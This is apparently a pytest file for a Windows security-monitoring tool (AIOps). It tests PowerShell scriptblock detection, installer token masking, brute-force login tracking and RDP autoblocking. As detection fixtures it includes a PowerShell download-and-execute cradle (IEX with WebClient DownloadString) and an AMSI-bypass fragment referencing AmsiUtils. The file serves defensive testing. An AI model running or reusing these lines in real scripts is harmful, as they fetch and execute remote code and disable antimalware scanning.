"""2.66.0 Windows 판정 — PowerShell 오탐, 본인 접속, 계정 이름 노출, 토큰 가림"""
import asyncio

from test_v2550_threatmap import _hub
from test_v2610_windows import _ev, _fail, _ok

HEAD = "#requires -version 3.0\n\ntry { Microsoft.PowerShell.Core\\Set-StrictMode -Off } catch { }\n\n$script:MyModule = $MyInvocation.MyCommand.ScriptBlock.Module\n\n$script:ClassName = 'ROOT/Microsoft/Windows/SMB/MSFT_SmbShare'\n"


def _ps(text, block="b1", part=1, total=1):
    from app.agents import normalize
    import time
    return normalize({"EventID": 4104, "Channel": "Microsoft-Windows-PowerShell/Operational", "ProviderName": "Microsoft-Windows-PowerShell", "Level": 3, "StringInserts": [str(part), str(total), text, block, ""],
                      "Message": f"Scriptblock 텍스트를 만드는 중({part}/{total}):\r\n{text}", "aiops_host": "web01", "aiops_kind": "vm", "date": time.time()}, "10.0.0.1", lambda s: "info")[1]


def _detail(h):
    return asyncio.run(h.win.detail("web01"))


def test_builtin_module_code_is_not_suspicious(tmp_path):
    e, h = _hub(tmp_path)
    w = h.win
    for i in range(1, 7):
        r = w.handle(_ps(HEAD if i == 1 else "$x = 1 } else {", "b1", i, 6))
        assert (r is not None) == (i == 1)                    # 원문은 모듈마다 하루 한 번만
    assert w.handle(_ps(HEAD, "b1-again")) is None
    assert _detail(h)["ps"] == [] and not [x for x in e.events if x.attrs.get("win_synthetic")]
    # 자동 생성 코드로 위장해도 위험 명령이 있으면 잡음(앞·뒤 조각 모두)
    w.handle(_ps(HEAD + "\nIEX (New-Object Net.WebClient).DownloadString('http://x')", "b2"))
    w.handle(_ps(HEAD, "b3", 1, 2))
    w.handle(_ps("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "b3", 2, 2))
    ps = _detail(h)["ps"]
    assert len(ps) == 2 and {p["sev"] for p in ps} == {"error"} and any("AmsiUtils" in p["msg"] for p in ps)


def test_own_installer_is_info_and_token_masked(tmp_path):
    e, h = _hub(tmp_path)
    tok = "aiops_" + "Ab1_" * 10
    ev = _ps("$ErrorActionPreference='Stop'; $s='https://a.lab:8630'; $f=Join-Path $PWD 'install-agent.ps1'; x -Token " + tok, "b9")
    assert tok not in ev.message and tok not in str(ev.attrs)
    h.win.handle(ev)
    h.win.handle(_ev(7045, ["Fluent Bit (VCF AIops agent)", '"C:\\Program Files\\fluent-bit\\bin\\fluent-bit.exe" -c x', "", "", ""], ch="System", prov="Service Control Manager"))
    d = _detail(h)
    assert d["ps"][0]["sev"] == "info" and d["events"][0]["sev"] == "info"


def test_powershell_does_not_hide_account_changes(tmp_path):
    e, h = _hub(tmp_path)
    h.win.handle(_ev(4720, ["helper", "WEB01", "S-1", "S-2", "Administrator", "WEB01", "0x1", "-"]))
    for i in range(500):
        h.win.handle(_ps("Get-Thing", f"n{i}"))
    d = _detail(h)
    assert [r["eid"] for r in d["events"]] == [4720] and len(d["ps"]) == 40


def test_old_false_positives_are_cleaned(tmp_path):
    e, h = _hub(tmp_path)

    async def go():
        q = "INSERT INTO win_event(ts,host,kind,user,ip,sev,eid,msg) VALUES(?,?,?,?,?,?,?,?)"
        for m in ("의심스러운 PowerShell: Scriptblock 텍스트를 만드는 중(1/6):\n" + HEAD, "의심스러운 PowerShell: Scriptblock 텍스트를 만드는 중(3/6): ization_x", "의심스러운 PowerShell: Scriptblock 텍스트를 만드는 중(1/1): evil"):
            await e.store.x(q, (1e9, "web01", "powershell", "", "", "error", 4104, m))
        await h.win.load()
        return await e.store.q("SELECT msg FROM win_event")
    r = asyncio.run(go())
    assert len(r) == 1 and r[0]["msg"].endswith("evil")


def test_trusted_ip_and_exposed_accounts(tmp_path):
    e, h = _hub(tmp_path)
    w, mine = h.win, "203.0.113.50"
    h.own_nets = []
    for ip in ("185.220.101.5", "185.220.101.6", "185.220.101.7"):
        for u in ("chulsoo", "chuIsoo", "cctv"):
            w.handle(_fail(ip, u))
    asyncio.run(w.set_trust("web01", mine, True, "admin"))
    for _ in range(4):
        w.handle(_fail(mine, "chulsoo"))
    w.handle(_ok(mine, "chulsoo"))
    d = _detail(h)
    assert not [x for x in e.events if x.attrs.get("category") == "account-takeover"]
    a = next(x for x in d["attackers"] if x["ip"] == mine)
    assert a["mine"] and a["ok"] and "_all" not in a and next(r for r in d["logins"] if r["kind"] == "login")["sev"] == "info"
    assert d["exposed"] == {"accounts": [{"user": "chulsoo", "ips": 3}], "misread": [{"user": "chuIsoo", "ips": 3}]}
    asyncio.run(w.set_trust("web01", mine, False, "admin"))
    assert not any(x["mine"] for x in _detail(h)["attackers"])
    assert (("web01", mine)) not in w.trust


def test_direct_public_ip_and_remapped_port(tmp_path):
    """2.67.0 공인 IP 직접 연결은 FortiGate 로 못 막음 · 포트를 바꿔 공개해도 위험"""
    from types import SimpleNamespace as NS
    from test_v2590_forti_nsx import _forti, _poll
    e, h = _hub(tmp_path)
    e.connectors = [NS(type="vcenter", name="vc", topology={"vms": {"web01": {"ips": ["8.8.4.4", "10.0.0.5"], "os": "Windows"}, "in01": {"ips": ["10.0.0.6"], "os": "Windows"}}})]
    h.win.handle(_fail())
    h.win.handle(_fail(host="in01"))
    assert _detail(h)["direct"] is True and asyncio.run(h.win.detail("in01"))["direct"] is False
    f = _forti()
    _poll(f)
    f.fw["vips"] = [{"name": "x", "ext": "203.0.113.20", "map": "10.0.0.6", "port": "50000", "mport": "3389", "proto": "tcp", "off": False}]
    assert any("50000" in r["title"] and r["level"] == "bad" for r in f.risks())


def test_attack_map_by_country(tmp_path):
    """2.68.0 나라별 실패·성공·내 접속 — 내부 주소는 뺌"""
    e, h = _hub(tmp_path)
    w = h.win
    h.geo.country = lambda ip: {"1.1.1.1": "AU", "9.9.9.9": "US", "9.9.9.10": "US", "8.8.8.8": "KR"}.get(ip, "")
    for ip, k in (("1.1.1.1", 5), ("9.9.9.9", 7), ("9.9.9.10", 2), ("8.8.8.8", 1), ("10.0.0.9", 9)):
        for _ in range(k):
            w.handle(_fail(ip))
    w.handle(_ok("9.9.9.10"))
    w.handle(_ok("8.8.8.8"))
    asyncio.run(w.set_trust("web01", "8.8.8.8", True, "a"))
    m = _detail(h)["map"]
    c = {x["cc"]: x for x in m["countries"]}
    assert set(c) == {"AU", "US", "KR"} and (c["US"]["fail"], c["US"]["ips"], c["US"]["ok"]) == (9, 2, 1)
    assert c["US"]["list"][0]["ip"] == "9.9.9.10" and c["KR"]["mine"] == 1 and c["KR"]["ok"] == 0 and m["home"]["label"] == "web01"


def test_autoblock_event_marks_attackers(tmp_path):
    """2.69.0 서버가 스스로 막은 주소·대역이 공격 목록에 표시되고 변경 목록에는 섞이지 않음"""
    e, h = _hub(tmp_path)
    for ip in ("5.5.5.5", "7.7.7.9", "6.6.6.6"):
        for _ in range(3):
            h.win.handle(_fail(ip))
    for x in ("5.5.5.5", "7.7.7.0/24"):
        h.win.handle(_ev(1001, [f"AUTOBLOCK ip={x} count=3 days=7"], ch="Application", prov="AIOps AutoBlock"))
    d = _detail(h)
    a = {r["ip"]: bool(r["auto"]) for r in d["attackers"]}
    assert a == {"5.5.5.5": True, "7.7.7.9": True, "6.6.6.6": False} and d["autoblock"]["n"] == 2 and d["events"] == []


def test_autoblock_expired_is_not_shown(tmp_path):
    import time
    e, h = _hub(tmp_path)
    t = time.time() - 1800
    for ip, m in (("5.5.5.5", 15), ("6.6.6.6", 10080)):
        for _ in range(3):
            h.win.handle(_fail(ip))
        h.win.handle(_ev(1001, [f"AUTOBLOCK ip={ip} count=3 days=7 minutes={m}"], ch="Application", prov="AIOps AutoBlock", ts=t))
    a = {r["ip"]: bool(r["auto"]) for r in _detail(h)["attackers"]}
    assert a == {"5.5.5.5": False, "6.6.6.6": True}


def test_autoblock_script_guards():
    from pathlib import Path
    raw = (Path(__file__).resolve().parents[1] / "deploy/agents/windows/rdp-autoblock.ps1").read_bytes()
    s = raw.decode("utf-8-sig")
    assert raw[:3] == b"\xef\xbb\xbf" and "if (-not $part.Count) { continue }" in s and "Get-OffProfiles" in s and "[int]$Max = 3" in s and "Invoke-WebRequest" not in s
